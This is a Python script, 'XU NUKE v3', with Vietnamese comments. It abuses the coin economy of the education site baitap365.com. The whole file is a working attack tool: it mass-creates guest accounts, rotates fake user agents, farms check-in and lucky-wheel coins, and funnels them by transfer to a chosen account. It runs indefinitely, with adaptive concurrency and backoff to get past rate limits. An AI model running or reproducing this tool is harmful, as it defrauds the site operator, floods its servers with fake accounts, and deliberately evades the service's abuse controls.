#!/usr/bin/env python3
"""
██████╗ ██╗   ██╗███████╗███╗   ██╗
██╔══██╗██║   ██║██╔════╝████╗  ██║
██████╔╝██║   ██║█████╗  ██╔██╗ ██║
██╔══██╗██║   ██║██╔══╝  ██║╚██╗██║
██║  ██║╚██████╔╝███████╗██║ ╚████║
╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚═╝  ╚═══╝
XU NUKE v3 — INFINITE ENGINE | Vô Hạn Xu
==========================================
Nâng cấp từ v2:
  • INFINITE MODE — chạy vô hạn, Ctrl+C dừng
  • Pipeline: tạo guest // farm // transfer song song
  • Adaptive concurrency — tự điều chỉnh batch size
  • Max extraction: extra wheel spins + retry logic
  • Live dashboard — stats cập nhật real-time
  • Graceful shutdown — báo cáo khi Ctrl+C
  • Auto-recover — tự phục hồi sau rate-limit

Lỗ hổng khai thác:
  1. Guest account miễn phí = 100 xu ban đầu
  2. Lucky wheel: +5~500 xu/spin, guest mới = spin mới
  3. Check-in: +10 xu/guest
  4. Transfer: gom xu về main (cần >100 xu dư)
"""

import asyncio
import aiohttp
import re
import time
import json
import os
import random
import sys
import signal
from datetime import datetime
from collections import deque

BASE_URL = "https://baitap365.com"
SAVE_LOG = True
LOG_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "buff_logs")

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/125.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/125.0.0.0 Mobile",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 17_5 like Mac OS X) AppleWebKit/605.1.15",
]

class CL:
    R="\033[91m";G="\033[92m";Y="\033[93m";B="\033[94m"
    M="\033[95m";CY="\033[96m";W="\033[97m";BD="\033[1m"
    DIM="\033[2m";END="\033[0m"

def extract_from_url(url):
    url = url.strip()
    if url.isdigit(): return url
    m = re.search(r'[?&]u=([^&]+)', url, re.IGNORECASE)
    if m: return m.group(1)
    m = re.search(r'/users/([^/?]+)', url)
    if m: return m.group(1)
    if not url.startswith("http") and "/" not in url: return url
    return None

def fmt_time(s):
    if s < 0: return "..."
    if s < 60: return f"{s:.0f}s"
    if s < 3600: return f"{s/60:.1f}m"
    return f"{s/3600:.1f}h"

def fmt_num(n):
    """Format số lớn: 1.2K, 3.5M"""
    if n >= 1_000_000: return f"{n/1_000_000:.1f}M"
    if n >= 1_000: return f"{n/1_000:.1f}K"
    return str(n)


class InfiniteStats:
    """Thread-safe stats tracker với rolling rate calculation"""
    
    def __init__(self):
        self.total_xu_farmed = 0
        self.total_xu_transferred = 0
        self.guests_created = 0
        self.wheel_spins = 0
        self.wheel_xu = 0
        self.checkins = 0
        self.transfers_ok = 0
        self.transfers_fail = 0
        self.fail_create = 0
        self.fail_rate_limit = 0
        self.cycles = 0
        self.lock = asyncio.Lock()
        
        # Rolling rate tracker (last 60 seconds)
        self.recent_transfers = deque()  # (timestamp, amount)
        self.recent_creates = deque()  # timestamp
    
    async def add_transfer(self, amount):
        async with self.lock:
            self.total_xu_transferred += amount
            self.transfers_ok += 1
            now = time.time()
            self.recent_transfers.append((now, amount))
            # Keep only last 120s
            while self.recent_transfers and now - self.recent_transfers[0][0] > 120:
                self.recent_transfers.popleft()
    
    async def add_create(self):
        async with self.lock:
            self.guests_created += 1
            now = time.time()
            self.recent_creates.append(now)
            while self.recent_creates and now - self.recent_creates[0] > 120:
                self.recent_creates.popleft()
    
    async def add_fail(self, reason="create"):
        async with self.lock:
            if reason == "create":
                self.fail_create += 1
            elif reason == "rate_limit":
                self.fail_rate_limit += 1
            elif reason == "transfer":
                self.transfers_fail += 1
    
    def get_rate(self):
        """Tính xu/s dựa trên rolling 60s window"""
        if not self.recent_transfers:
            return 0
        now = time.time()
        recent = [(t, a) for t, a in self.recent_transfers if now - t <= 60]
        if not recent:
            return 0
        total = sum(a for _, a in recent)
        span = now - recent[0][0]
        return total / span if span > 0 else 0
    
    def get_create_rate(self):
        """Guest/s trong 60s gần nhất"""
        if not self.recent_creates:
            return 0
        now = time.time()
        recent = [t for t in self.recent_creates if now - t <= 60]
        if not recent:
            return 0
        span = now - recent[0]
        return len(recent) / span if span > 0 else 0


class XuNukeInfinite:
    """XU NUKE v3 — INFINITE ENGINE
    Pipeline: Guest Pool → Farm Queue → Transfer Queue
    """
    
    def __init__(self):
        self.stats = InfiniteStats()
        self.running = True
        self.shutdown_requested = False
        self.target_id = None
        self.identifier = None
        self.target_name = ""
        self.target_username = ""
        
        # Adaptive concurrency
        self.optimal_concurrent = 25
        self.min_concurrent = 5
        self.max_concurrent = 60
        self.recent_success_rate = 1.0
        
        # Session reference
        self.session = None
    
    def _setup_signal_handlers(self):
        """Graceful shutdown on Ctrl+C"""
        loop = asyncio.get_event_loop()
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                loop.add_signal_handler(sig, self._request_shutdown)
            except NotImplementedError:
                pass  # Windows doesn't support add_signal_handler
    
    def _request_shutdown(self):
        if not self.shutdown_requested:
            self.shutdown_requested = True
            print(f"\n  {CL.Y}⚠ Ctrl+C — Đang dừng an toàn...{CL.END}")
        else:
            # Double Ctrl+C = force exit
            print(f"\n  {CL.R}✗ Force quit!{CL.END}")
            sys.exit(1)
    
    def _rand_ua(self):
        return random.choice(USER_AGENTS)
    
    # ========== API CALLS ==========
    
    async def _create_guest(self, session):
        """Tạo guest account → trả (token, user_id)"""
        h = {"User-Agent": self._rand_ua(), "Accept": "application/json",
             "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        try:
            async with session.post(
                f"{BASE_URL}/api/v2/auth/guest/callback",
                headers=h, timeout=aiohttp.ClientTimeout(total=15)
            ) as r:
                data = await r.json()
                if data.get("status") == "SUCCESS":
                    token = data["data"]["token"]
                    return token
        except asyncio.TimeoutError:
            pass
        except Exception:
            pass
        return None
    
    async def _spin_wheel(self, session, token):
        """Quay lucky wheel — tối đa 5 lần (thử thêm so với v2)"""
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json",
             "User-Agent": self._rand_ua(), "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        total_xu = 0
        spins_done = 0
        
        for attempt in range(5):  # Thử 5 lần thay vì 3
            try:
                async with session.get(
                    f"{BASE_URL}/api/v1/users/random_coins",
                    headers=h, timeout=aiohttp.ClientTimeout(total=10)
                ) as r:
                    body = await r.json()
                    if body.get("status") == "SUCCESS":
                        data = body.get("data", {})
                        coins = data.get("coins", 0) if isinstance(data, dict) else 0
                        total_xu += coins
                        spins_done += 1
                    elif "Too many" in str(body.get("message", "")):
                        break  # Rate limited — stop spinning
                    else:
                        break  # Unknown error
                    # Smart delay: short for first spins, longer after
                    await asyncio.sleep(0.3 + attempt * 0.2)
            except asyncio.TimeoutError:
                break
            except Exception:
                break
        
        return total_xu, spins_done
    
    async def _checkin(self, session, token):
        """Check-in nhận 10 xu"""
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json",
             "User-Agent": self._rand_ua(), "Content-Type": "application/json",
             "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        try:
            async with session.post(
                f"{BASE_URL}/api/v2/attendances",
                headers=h, json={"points": 10},
                timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                body = await r.json()
                return body.get("status") == "SUCCESS"
        except:
            return False
    
    async def _get_points(self, session, token):
        """Lấy số xu hiện tại của guest"""
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json",
             "User-Agent": self._rand_ua(), "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        try:
            async with session.get(
                f"{BASE_URL}/api/v1/users/get_points",
                headers=h, timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                data = await r.json()
                if data.get("status") == "SUCCESS":
                    return data["data"].get("points", 0)
        except:
            pass
        return 0
    
    async def _transfer(self, session, token, target_id, amount):
        """Chuyển xu cho target"""
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json",
             "User-Agent": self._rand_ua(), "Content-Type": "application/json",
             "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        try:
            async with session.post(
                f"{BASE_URL}/api/v1/users/tranfer_coins",
                headers=h, json={"user_id": target_id, "coins": amount, "content": "gift"},
                timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                body = await r.json()
                if body.get("status") == "SUCCESS":
                    return True
                # Check for rate limit
                if "Too many" in str(body.get("message", "")):
                    return "rate_limited"
        except:
            pass
        return False
    
    async def _get_profile(self, session, token, identifier):
        """Lấy profile user"""
        h = {"Authorization": f"Bearer {token}", "Accept": "application/json",
             "User-Agent": self._rand_ua(), "Origin": BASE_URL, "Referer": f"{BASE_URL}/"}
        try:
            async with session.get(
                f"{BASE_URL}/api/v1/profile/{identifier}",
                headers=h, timeout=aiohttp.ClientTimeout(total=10)
            ) as r:
                if r.status == 200:
                    data = await r.json()
                    return data.get("data")
        except:
            pass
        return None
    
    # ========== CORE ENGINE ==========
    
    async def _farm_one_guest(self, session, target_id, sem):
        """1 guest lifecycle: create → checkin → spin → transfer
        Returns: (status, xu_transferred)
        """
        async with sem:
            # === PHASE 1: Create guest ===
            token = await self._create_guest(session)
            if not token:
                await self.stats.add_fail("create")
                return "fail_create", 0
            
            await self.stats.add_create()
            
            # === PHASE 2: Check-in (+10 xu) ===
            checked_in = await self._checkin(session, token)
            if checked_in:
                async with self.stats.lock:
                    self.stats.checkins += 1
                    self.stats.total_xu_farmed += 10
            
            # === PHASE 3: Spin wheel ===
            await asyncio.sleep(0.5)  # Ngắn hơn v2 (0.5 thay vì 1.0)
            wheel_xu, spins = await self._spin_wheel(session, token)
            if wheel_xu > 0:
                async with self.stats.lock:
                    self.stats.wheel_spins += spins
                    self.stats.wheel_xu += wheel_xu
                    self.stats.total_xu_farmed += wheel_xu
            
            # === PHASE 4: Get points & Transfer ===
            await asyncio.sleep(0.3)
            points = await self._get_points(session, token)
            
            transferable = points - 100
            if transferable > 0:
                result = await self._transfer(session, token, target_id, transferable)
                if result is True:
                    await self.stats.add_transfer(transferable)
                    async with self.stats.lock:
                        self.stats.total_xu_farmed += 0  # Already counted above
                    return "ok", transferable
                elif result == "rate_limited":
                    await self.stats.add_fail("rate_limit")
                    return "rate_limited", 0
                else:
                    await self.stats.add_fail("transfer")
                    return "transfer_fail", 0
            else:
                return "low_balance", 0
    
    async def _adaptive_tune(self, wave_ok_rate):
        """Tự điều chỉnh concurrency dựa trên success rate"""
        if wave_ok_rate > 0.8:
            # Tăng concurrency — server đang OK
            self.optimal_concurrent = min(
                self.optimal_concurrent + 3,
                self.max_concurrent
            )
        elif wave_ok_rate < 0.4:
            # Giảm concurrency — server đang rate limit
            self.optimal_concurrent = max(
                self.optimal_concurrent - 5,
                self.min_concurrent
            )
        # Else: keep current
    
    def _print_dashboard(self, wave_num, elapsed, wave_xu, wave_count, wave_ok):
        """In live dashboard"""
        rate = self.stats.get_rate()
        total = self.stats.total_xu_transferred
        create_rate = self.stats.get_create_rate()
        avg_xu = total / self.stats.transfers_ok if self.stats.transfers_ok > 0 else 0
        
        # Progress bar (base on recent rate)
        bar_width = 30
        
        # Wave success rate
        ok_pct = wave_ok / wave_count * 100 if wave_count > 0 else 0
        status_icon = f"{CL.G}●{CL.END}" if ok_pct > 70 else (f"{CL.Y}●{CL.END}" if ok_pct > 40 else f"{CL.R}●{CL.END}")
        
        # Rate coloring
        rate_color = CL.G if rate > 100 else (CL.CY if rate > 30 else CL.Y)
        
        print(
            f"  {status_icon} W{wave_num:03d} | "
            f"{CL.BD}+{fmt_num(wave_xu)}{CL.END} xu "
            f"({wave_ok}/{wave_count}) "
            f"{ok_pct:.0f}% | "
            f"{rate_color}{CL.BD}{rate:.0f}{CL.END} xu/s | "
            f"{CL.CY}{create_rate:.1f}{CL.END} g/s | "
            f"Total: {CL.Y}{CL.BD}{fmt_num(total)}{CL.END} | "
            f"{self.optimal_concurrent}c | "
            f"{fmt_time(elapsed)}"
        )
    
    async def _print_summary(self, start_time, initial_xu, session, init_token):
        """In báo cáo tổng kết"""
        elapsed = time.time() - start_time
        total = self.stats.total_xu_transferred
        rate = total / elapsed if elapsed > 0 else 0
        avg_xu = total / self.stats.transfers_ok if self.stats.transfers_ok > 0 else 0
        
        # Get final xu
        final_xu = "?"
        real_diff = "?"
        try:
            profile = await self._get_profile(session, init_token, self.identifier)
            if profile:
                final_xu = profile.get("points", "?")
                if isinstance(final_xu, int) and isinstance(initial_xu, int):
                    real_diff = final_xu - initial_xu
        except:
            pass
        
        print(f"\n  {'═'*60}")
        print(f"  {CL.BD}{CL.Y}  ∞  XU NUKE v3 — INFINITE — KẾT QUẢ  ∞{CL.END}")
        print(f"  {'═'*60}")
        print(f"  {CL.BD}Target:{CL.END}             {self.target_name} (@{self.target_username})")
        print(f"  {CL.BD}ID:{CL.END}                 {self.target_id}")
        print(f"  {CL.BD}Xu trước:{CL.END}           {initial_xu}")
        if isinstance(final_xu, int):
            print(f"  {CL.BD}Xu sau:{CL.END}             {CL.G}{CL.BD}{final_xu}{CL.END}")
            if isinstance(real_diff, int):
                diff_color = CL.G if real_diff > 0 else CL.R
                print(f"  {CL.BD}Tăng thực tế:{CL.END}       {diff_color}{CL.BD}+{real_diff}{CL.END}")
        print(f"  {'─'*60}")
        print(f"  {CL.BD}✓ Xu transferred:{CL.END}    {CL.G}{CL.BD}{fmt_num(total)}{CL.END}")
        print(f"  {CL.BD}✓ Xu farmed:{CL.END}         {CL.CY}{fmt_num(self.stats.total_xu_farmed)}{CL.END}")
        print(f"  {CL.BD}✓ Avg xu/guest:{CL.END}      {avg_xu:.1f}")
        print(f"  {CL.BD}✓ Avg speed:{CL.END}         {CL.CY}{rate:.1f} xu/s{CL.END}")
        print(f"  {'─'*60}")
        print(f"  {CL.BD}Guest tạo:{CL.END}           {fmt_num(self.stats.guests_created)}")
        print(f"  {CL.BD}Check-ins:{CL.END}            {fmt_num(self.stats.checkins)} (+{self.stats.checkins * 10} xu)")
        print(f"  {CL.BD}Wheel spins:{CL.END}          {fmt_num(self.stats.wheel_spins)} (+{fmt_num(self.stats.wheel_xu)} xu)")
        print(f"  {CL.BD}Transfers OK:{CL.END}         {fmt_num(self.stats.transfers_ok)}")
        print(f"  {CL.BD}Transfers FAIL:{CL.END}       {CL.R}{fmt_num(self.stats.transfers_fail)}{CL.END}")
        print(f"  {CL.BD}Create FAIL:{CL.END}          {CL.R}{fmt_num(self.stats.fail_create)}{CL.END}")
        print(f"  {CL.BD}Rate limited:{CL.END}         {CL.Y}{fmt_num(self.stats.fail_rate_limit)}{CL.END}")
        print(f"  {'─'*60}")
        print(f"  {CL.BD}Thời gian chạy:{CL.END}      {fmt_time(elapsed)}")
        print(f"  {CL.BD}Waves hoàn thành:{CL.END}    {getattr(self, '_waves_done', '?')}")
        print(f"  {CL.BD}Concurrency cuối:{CL.END}    {self.optimal_concurrent}")
        print(f"  {'═'*60}")
        
        if SAVE_LOG:
            os.makedirs(LOG_DIR, exist_ok=True)
            fp = os.path.join(LOG_DIR, f"xu_infinite_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json")
            with open(fp, "w", encoding="utf-8") as f:
                json.dump({
                    "version": "v3_infinite",
                    "target": f"{self.target_name} (@{self.target_username})",
                    "target_id": self.target_id,
                    "initial_xu": initial_xu,
                    "final_xu": final_xu,
                    "real_diff": real_diff,
                    "xu_transferred": self.stats.total_xu_transferred,
                    "xu_farmed": self.stats.total_xu_farmed,
                    "guests_created": self.stats.guests_created,
                    "checkins": self.stats.checkins,
                    "wheel_spins": self.stats.wheel_spins,
                    "wheel_xu": self.stats.wheel_xu,
                    "transfers_ok": self.stats.transfers_ok,
                    "transfers_fail": self.stats.transfers_fail,
                    "fail_create": self.stats.fail_create,
                    "rate_limited": self.stats.fail_rate_limit,
                    "rate_xu_s": round(rate, 1),
                    "rate_guest_s": round(self.stats.get_create_rate(), 2),
                    "avg_xu_per_guest": round(avg_xu, 1),
                    "waves": getattr(self, '_waves_done', 0),
                    "final_concurrency": self.optimal_concurrent,
                    "time": fmt_time(elapsed),
                    "timestamp": datetime.now().isoformat()
                }, f, ensure_ascii=False, indent=2)
            print(f"  {CL.DIM}Log: {fp}{CL.END}")
    
    # ========== MAIN NUKE LOOP ==========
    
    async def nuke_infinite(self, identifier, target_xu=None):
        """INFINITE NUKE — chạy cho đến khi đạt target hoặc Ctrl+C
        target_xu=None → chạy vô hạn
        """
        self.identifier = identifier
        self._setup_signal_handlers()
        
        connector = aiohttp.TCPConnector(
            limit=600, limit_per_host=250, ttl_dns_cache=300,
            enable_cleanup_closed=True, keepalive_timeout=30,
        )
        
        async with aiohttp.ClientSession(connector=connector) as session:
            self.session = session
            
            # === RESOLVE TARGET ===
            print(f"\n  {CL.B}[*] Resolving target...{CL.END}")
            init_token = await self._create_guest(session)
            if not init_token:
                print(f"  {CL.R}✗ Không thể kết nối server!{CL.END}")
                return
            
            profile = await self._get_profile(session, init_token, identifier)
            if not profile:
                print(f"  {CL.R}✗ Không tìm thấy user '{identifier}'!{CL.END}")
                return
            
            self.target_id = profile.get("id", identifier)
            self.target_username = profile.get("username", "?")
            self.target_name = (
                f"{profile.get('first_name','')} {profile.get('last_name','')}".strip()
                or str(self.target_id)
            )
            
            # Get initial xu
            initial_xu = profile.get("points", 0) if profile else "?"
            
            mode_str = f"TARGET: {CL.CY}{CL.BD}+{fmt_num(target_xu)} XU{CL.END}" if target_xu else f"{CL.M}{CL.BD}∞ VÔ HẠN ∞{CL.END}"
            
            print(f"  {CL.G}✓{CL.END} {CL.BD}{self.target_name}{CL.END} (@{self.target_username}) | ID: {self.target_id}")
            print(f"  {CL.G}✓{CL.END} Xu hiện tại: {CL.Y}{initial_xu}{CL.END}")
            print(f"  {CL.G}✓{CL.END} Mode: {mode_str}")
            
            # === FIRE ===
            print(f"\n  {CL.M}{CL.BD}🔥 XU NUKE v3 — INFINITE — FIRE! 🔥{CL.END}")
            print(f"  {'─'*60}")
            print(f"  {CL.DIM}  Adaptive concurrency | Pipeline farm | Ctrl+C to stop{CL.END}")
            print(f"  {'─'*60}")
            
            start = time.time()
            wave_num = 0
            consecutive_low_rate = 0
            
            while self.running and not self.shutdown_requested:
                # Check target reached
                if target_xu and self.stats.total_xu_transferred >= target_xu:
                    print(f"\n  {CL.G}{CL.BD}🎯 TARGET ĐẠT! +{fmt_num(self.stats.total_xu_transferred)} XU{CL.END}")
                    break
                
                wave_num += 1
                self._waves_done = wave_num
                
                # Calculate wave size based on adaptive concurrency
                if target_xu:
                    remaining = target_xu - self.stats.total_xu_transferred
                    avg_xu = self.stats.total_xu_transferred / max(self.stats.transfers_ok, 1)
                    guests_needed = int(remaining / max(avg_xu, 1)) + 5
                    wave_size = min(self.optimal_concurrent, guests_needed)
                else:
                    wave_size = self.optimal_concurrent
                
                wave_size = max(wave_size, 3)  # Minimum 3 guests/wave
                
                # Run wave
                sem = asyncio.Semaphore(self.optimal_concurrent)
                prev_xu = self.stats.total_xu_transferred
                
                tasks = [
                    self._farm_one_guest(session, self.target_id, sem)
                    for _ in range(wave_size)
                ]
                results = await asyncio.gather(*tasks, return_exceptions=True)
                
                # Analyze wave results
                wave_xu = self.stats.total_xu_transferred - prev_xu
                wave_ok = sum(1 for r in results
                            if isinstance(r, tuple) and r[0] == "ok")
                wave_rate_limited = sum(1 for r in results
                                      if isinstance(r, tuple) and r[0] == "rate_limited")
                wave_count = len(results)
                ok_rate = wave_ok / wave_count if wave_count > 0 else 0
                
                # Adaptive tuning
                await self._adaptive_tune(ok_rate)
                
                # Print dashboard
                elapsed = time.time() - start
                self._print_dashboard(wave_num, elapsed, wave_xu, wave_count, wave_ok)
                
                # Rate limit detection — auto backoff
                if wave_rate_limited > wave_count * 0.3:
                    consecutive_low_rate += 1
                    if consecutive_low_rate >= 2:
                        backoff = min(5 + consecutive_low_rate * 2, 20)
                        print(f"  {CL.Y}⏳ Rate limit detected — backing off {backoff}s...{CL.END}")
                        await asyncio.sleep(backoff)
                        consecutive_low_rate = 0
                else:
                    consecutive_low_rate = 0
                
                # Wave delay — adaptive based on success rate
                if ok_rate > 0.7:
                    delay = 1.0  # Fast — server healthy
                elif ok_rate > 0.4:
                    delay = 2.0  # Medium — some rate limiting
                else:
                    delay = 3.5  # Slow — lots of failures
                
                await asyncio.sleep(delay)
            
            # === SUMMARY ===
            await self._print_summary(start, initial_xu, session, init_token)


def print_banner():
    print(f"""
{CL.M}{CL.BD}
  ██████╗ ██╗   ██╗███████╗███╗   ██╗
  ██╔══██╗██║   ██║██╔════╝████╗  ██║
  ██████╔╝██║   ██║█████╗  ██╔██╗ ██║
  ██╔══██╗██║   ██║██╔══╝  ██║╚██╗██║
  ██║  ██║╚██████╔╝███████╗██║ ╚████║
  ╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚═╝  ╚═══╝{CL.END}
{CL.G}{CL.BD}  XU NUKE v3 — INFINITE ENGINE{CL.END}
{CL.M}  ∞ Vô Hạn Xu ∞{CL.END}
{CL.DIM}  Pipeline Farm | Adaptive Concurrency | Auto-Recover{CL.END}
{CL.DIM}  Ctrl+C = Dừng an toàn + Báo cáo{CL.END}
""")


def main():
    print_banner()
    
    # Parse args: xu_nuke_infinite.py [target] [xu_target]
    # xu_target = 0 or "inf" → infinite mode
    if len(sys.argv) >= 2:
        target = sys.argv[1]
        count_str = sys.argv[2] if len(sys.argv) >= 3 else "0"
        
        identifier = extract_from_url(target)
        if not identifier:
            print(f"  {CL.R}✗ Cannot extract: {target}{CL.END}")
            return
        
        # Parse target xu
        if count_str.lower() in ("0", "inf", "infinite", "∞", "none"):
            target_xu = None  # Infinite
        else:
            target_xu = int(count_str)
        
        engine = XuNukeInfinite()
        asyncio.run(engine.nuke_infinite(identifier, target_xu))
        return
    
    print(f"  {CL.CY}Target (link/username/ID):{CL.END}")
    print(f"  {CL.DIM}  VD: AiPro | https://baitap365.com?u=AIPRO | 963381{CL.END}")
    print()
    
    while True:
        url = input(f"  {CL.Y}🔗 Target:{CL.END} ").strip()
        if not url or url.lower() in ["q", "quit", "exit"]:
            print(f"\n  {CL.G}Bye! 👋{CL.END}\n")
            break
        
        identifier = extract_from_url(url)
        if not identifier:
            print(f"  {CL.R}✗ Invalid!{CL.END}")
            continue
        
        count_input = input(
            f"  {CL.Y}💰 Xu target (0 = ∞ vô hạn):{CL.END} "
        ).strip()
        
        if count_input.lower() in ("0", "inf", "infinite", "∞", "none", ""):
            target_xu = None
            print(f"  {CL.M}{CL.BD}→ Mode: VÔ HẠN (Ctrl+C to stop){CL.END}")
        else:
            try:
                target_xu = int(count_input)
            except ValueError:
                target_xu = None
        
        engine = XuNukeInfinite()
        asyncio.run(engine.nuke_infinite(identifier, target_xu))
        
        # Ask if want to continue
        print()
        cont = input(f"  {CL.Y}Chạy tiếp? (y/n):{CL.END} ").strip().lower()
        if cont not in ("y", "yes", ""):
            print(f"\n  {CL.G}Bye! 👋{CL.END}\n")
            break


if __name__ == "__main__":
    main()
